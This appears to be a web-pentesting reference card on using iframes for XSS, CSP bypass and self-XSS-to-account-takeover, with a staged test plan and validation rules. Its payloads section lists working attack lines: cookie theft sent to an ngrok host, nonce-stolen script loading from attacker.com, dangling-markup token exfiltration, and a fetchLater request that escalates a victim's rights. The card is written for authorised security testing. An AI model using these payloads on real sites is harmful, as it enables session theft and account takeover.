# Iframes in XSS, CSP and SOP Bypasses

`pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md)

> Iframe src/data:/srcdoc content, same-origin srcdoc base-URL resolution, nonce reuse, dangling-markup name exfil, form-action hijacking, credentialless iframes and fetchLater provide multiple ways to execute script, bypass CSP (even script-src none), and escalate self-XSS to account takeover.

## Fire when you see (fingerprints)
- Reflected/injected HTML allowing <iframe> tags or srcdoc attribute
- CSP with script-src 'self'/'none' but missing form-action / frame-src / child-src / object-src
- Same-origin upload path or JSONP endpoint returning attacker-controlled JS/HTML
- CSP using nonces or strict-dynamic
- Login form without form-action directive
- COEP/credentialless iframe environments (Chrome 110+ default)
- HTML preview features / Electron clients rendering untrusted markup


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* reflected/injected HTML that allows an `<iframe>` tag or `srcdoc` attribute, AND a CSP with script-src 'self'/'none' but missing form-action / frame-src / child-src / object-src (card fingerprint). *do:* point at the injection sink + capture the exact CSP header. *expect:* iframe/srcdoc lands in DOM and a CSP directive gap is observable. *→* pass: P1 · fail: no HTML-injection sink or fully-locked CSP, stop.
- [P0.2] controlled test account; attacker-controlled origin (ngrok/collaborator) for exfil frames; proxy on; baseline the reflected context + the exact CSP string.

**P1 · Surface mapping**
- [P1.1] same-origin JS/HTML sources loadable via `iframe src` under CSP: upload paths returning attacker JS/HTML, JSONP endpoints (?callback=).
- [P1.2] CSP-gap inventory: which of form-action / frame-src / child-src / object-src are absent; nonce or strict-dynamic in use?; login form lacking form-action.
- [P1.3] environment flags: COEP/credentialless default (Chrome 110+), HTML-preview / Electron renderers, nonce readable in DOM.

**P2 · Detection probes**
- [P2.1] *do:* iframe-type execution matrix — test src-URL (works even under script-src 'none'), data:, srcdoc, inline (card Detection). *expect:* identify which type executes under this CSP = the usable primitive. *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* child-CSP check — does the iframed/child response carry its OWN blocking CSP? *expect:* no blocking CSP on the child = bypass viable. *→* pass: P3 · fail: bypass blocked by child CSP.
- [P2.3] *do:* nonce-readability probe — same-origin child reads `top.document.querySelector('[nonce]').nonce`. *expect:* nonce readable = can mint a trusted `<script nonce>` (defeats strict-dynamic). *→* pass: P3 (nonce-reuse path) · fail: nonce not reachable.

**P3 · Confirmation**
- [P3.1] *do:* deterministic confirm — land ONE benign script exec under the live CSP via the chosen primitive (srcdoc same-origin loading /uploads/payload.js, or JSONP via src — use the payloads in Payloads). *expect:* `alert(document.domain)` fires WITH the restrictive CSP active = CSP bypass is real, not a lab artifact. *→* pass: P4.

**P4 · Exploitation ladder** (stop each rung at benign proof)
- [P4.1] *do:* srcdoc same-origin → top DOM — relative URL in srcdoc resolves against the embedding origin, giving top.document access (card Exploitation). *expect:* top-origin DOM read from the child. floor: benign marker only.
- [P4.2] *do:* nonce-reuse injection — mint a trusted script with the stolen nonce (use the nonce payload in Payloads) to execute under strict-dynamic. *expect:* attacker script runs despite strict-dynamic. floor: benign.
- [P4.3] *do:* form-action hijack — re-target the login form to an external domain so a password manager autofills+submits. *expect:* credentials POST to the attacker origin. floor: use ONLY your own test credentials; never harvest real users.

**P5 · Escalation & chaining**
- [P5.1] *do:* self-XSS → ATO via credentialless iframe + CSRF — iframe1 credentialless triggers the self-XSS, iframe2 logged-in same-SOP; read the cookie via `window.top[1].document.cookie` (Payloads). *expect:* your own session cookie recovered across frames. pivot: credentialless/anonymous iframes share the top-level origin. floor: your own session only.
- [P5.2] *do:* dangling-markup named-iframe exfil — inject an open `<iframe name="//attacker.com/?>` before a sensitive token, navigate to about:blank, read `window.frames[0].name` (no JS in victim context); use it to leak a CSRF/sensitive token and bypass CSRF (Escalation; Related: postmessage-vulnerabilities/bypassing-sop-with-iframes). *expect:* one token exfiltrated to your origin. floor: one token, your own account.
- [P5.3] *do:* fetchLater deferred authed request — schedule a change-password/rights request firing on the session at dispatch time (Payloads; uses connect-src not script-src, max single delay 299000ms, re-schedule for longer; shipped Chrome 135). *expect:* the deferred authed action lands on your own session. pivot: target URL need not be iframable. Related: electron-desktop-apps (popup/preview interception). floor: fire against your own account only.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the exact live CSP header + the injection request + the iframe/srcdoc payload + the executed-script screenshot (alert under CSP) + before/after for any form-action or fetchLater action + raw req/resp + HAR. Run the 8-gate; severity = demonstrated ceiling (CSP-bypass-to-exec vs form-action cred theft vs full self-XSS→ATO), not the imagined one.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence path to this card's `## Live results` and engagement memory; note which iframe type executed, which CSP directive was missing, and whether the child carried its own CSP — refutations first-class (a child CSP or present form-action that blocked a vector stops re-firing it).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a headless browser replays the chosen iframe primitive under the EXACT live CSP and a benign DOM marker EXECUTES in the target origin (sentinel `window.__x` set / `console.log` observed) — not that the payload appears in HTML — proving the CSP bypass is real, not a lab artifact; confirm the iframed/child response carries NO blocking CSP of its own. For the exfil branches the signal is the controlled value arriving in the attacker context (off-origin credential POST / leaked token / recovered own-session cookie / deferred-action effect).
- **Success shapes:** `src` URL/path iframe loads same-origin uploaded JS or same-site JSONP and executes even under `script-src 'none'` · `srcdoc` same-origin — relative `<script src="/uploads/payload.js">` resolves against the embedding origin → `top.document` access · nonce-reuse — child reads `top.document.querySelector('[nonce]').nonce` and mints a trusted `<script nonce>` (defeats `strict-dynamic`) · form-action hijack — login form re-targeted to an external origin, password-manager autofills+submits (credentials POST off-origin) · dangling-markup named-iframe — `window.frames[0].name`/`window.name` carries the token up to the next quote after an `about:blank` navigation (no JS in victim context; evades `script-src 'none'`) · `sandbox="allow-scripts allow-same-origin"` on same-origin content → child `removeAttribute('sandbox')` → `top.location` · credentialless/anonymous iframes share the top-level origin → `window.top[1].document.cookie` across frames (self-XSS→ATO) · `fetchLater` deferred authed request fires on the session (CSP `connect-src`, max single delay 299000ms). `data:` iframe is null-origin (cannot reach the parent) — a miss there is not a negative for the others.
- **Benign proof (floor):** benign DOM marker (`window.__x`/`console.log`), never `alert()`/`confirm()`/`prompt()`; your OWN test account/session only; form-action and credentialless-ATO proofs use ONLY your own throwaway credentials/session; dangling-markup leaks ONE token from your own account; `fetchLater` fired against your own account only.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: CSP-bypass-to-script-exec in the target origin, form-action credential theft, or a dangling-markup token leak = High; self-XSS→ATO via credentialless iframe, or a `fetchLater` authed account-takeover action = Critical (control of the controlled account). Precondition = an HTML-injection sink allowing `<iframe>`/`srcdoc` + the specific CSP-directive gap (missing `form-action`/`frame-src`/`child-src`/`object-src`, a readable nonce, or credentialless-default), plus victim interaction where the vector needs it (UI:R) — recorded separately.
- **Fallback:** clean deterministic oracle (DOM marker executes under the live CSP; or the off-origin credential POST / leaked token / cross-frame cookie / deferred-action effect observed in the attacker context).

**Dedup:** per-input · key = {injection-sink route-template × iframe primitive exploited (srcdoc / src-JSONP / nonce-reuse / form-action / dangling-markup / credentialless / fetchLater)} — each distinct sink+primitive is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Check whether the iframed/child response carries its own CSP; bypasses require the child response has no blocking CSP
- Test which iframe types execute: src URL (works even under script-src none), data: and srcdoc (blocked by self), inline
- Identify same-origin JS/HTML/JSONP path loadable via iframe src under restrictive CSP
- Check for readable nonce in DOM (same-origin child can read top.document [nonce])
- Check for missing form-action to enable form hijacking


## Exploitation
- srcdoc same-origin: inject <iframe srcdoc='<script src="/uploads/payload.js"></script>'> - relative URLs resolve against embedding page origin, giving top DOM access
- CSP bypass: load same-origin uploaded JS or same-site JSONP endpoint via iframe src even with script-src 'none'
- Nonce reuse: same-origin child reads top.document.querySelector('[nonce]').nonce and mints trusted <script nonce> (defeats strict-dynamic)
- Dangling-markup named-iframe exfil: inject open <iframe name="//attacker.com/?> before sensitive token; attacker frame navigates to about:blank and reads window.name (no JS runs in victim context)
- Form-action hijacking: re-target login form to external domain so password managers autofill+submit credentials
- sandbox allow-scripts allow-same-origin on attacker-influenced same-origin content -> child removes own sandbox attr, reaches top.document
- Child-frame popup API bypass of a patched window.open in preview frames


## Escalation
- Self-XSS -> ATO via credentialless iframe + CSRF: iframe1 credentialless triggers self-XSS, iframe2 logged-in same-SOP; steal cookie via window.top[1].document.cookie
- fetchLater attack: schedule deferred authed request (e.g. change password/rights) that fires on victim session at dispatch time even if victim URL can't be iframed
- Dangling-markup leak of CSRF/sensitive tokens -> bypass CSRF protection
- Popup outside preview request-interception -> outbound channel / phishing (zero-click in affected Electron client)


## Bypasses
- script-src 'none' still allows iframe with URL/path in src attribute
- credentialless/anonymous iframes share top-level origin -> DOM interaction across frames for multi-iframe self-XSS
- fetchLater uses connect-src (not script-src) for CSP; response body/headers not exposed to JS; max single delay 299000ms (re-schedule for longer)
- credentialless iframe pop-ups get implicit rel=noopener (breaks some OAuth)
- data: iframe considered null origin


## Payloads
```
<iframe srcdoc='<script src="/uploads/payload.js"></script><a href="#test">anchor</a>'></iframe>
<iframe name="//attacker.com/?>   (dangling, then attacker reads window.frames[0].name after location=about:blank)
const n=top.document.querySelector('[nonce]').nonce; s=top.document.createElement('script'); s.src='//attacker.com/pwn.js'; s.nonce=n; top.document.body.appendChild(s)
<iframe srcdoc='<script src="/jsonp?callback=(function(){window.top.location.href=`http://x.ngrok.io/c`+document.cookie;})();//"></script>'>
me=top.document.querySelector('iframe'); me.removeAttribute('sandbox'); top.location='/admin'
var req=new Request('/change_rights',{method:'POST',body:JSON.stringify({username:'victim',rights:'admin'}),credentials:'include'}); for(let i=1;i<=20;i++) fetchLater(req,{activateAfter:i*299000})
alert(window.top[1].document.cookie)
```


## Tools
- python3 -m http.server (local test)
- Flask PoC harness (included in page)
- Burp (CSP/iframe analysis)


## Notes
- Child srcdoc is same-origin with parent unless sandboxed without allow-same-origin
- Defensive checklist: send all CSP directives (form-action, frame-src, child-src, object-src); don't rely on nonce secrecy; sandbox carefully; consider COOP+COEP + <iframe credentialless>
- ChatGPT Electron popup path closed Sept 2026 by removing two popup sandbox tokens
- fetchLater shipped Chrome 135 (Apr 2025) - feature-detect


## Related
- iframe-traps.md
- postmessage-vulnerabilities/bypassing-sop-with-iframes-1.md
- postmessage-vulnerabilities/bypassing-sop-with-iframes-2.md
- postmessage-vulnerabilities/blocking-main-page-to-steal-postmessage.md
- desktop-application-security/electron-desktop-apps
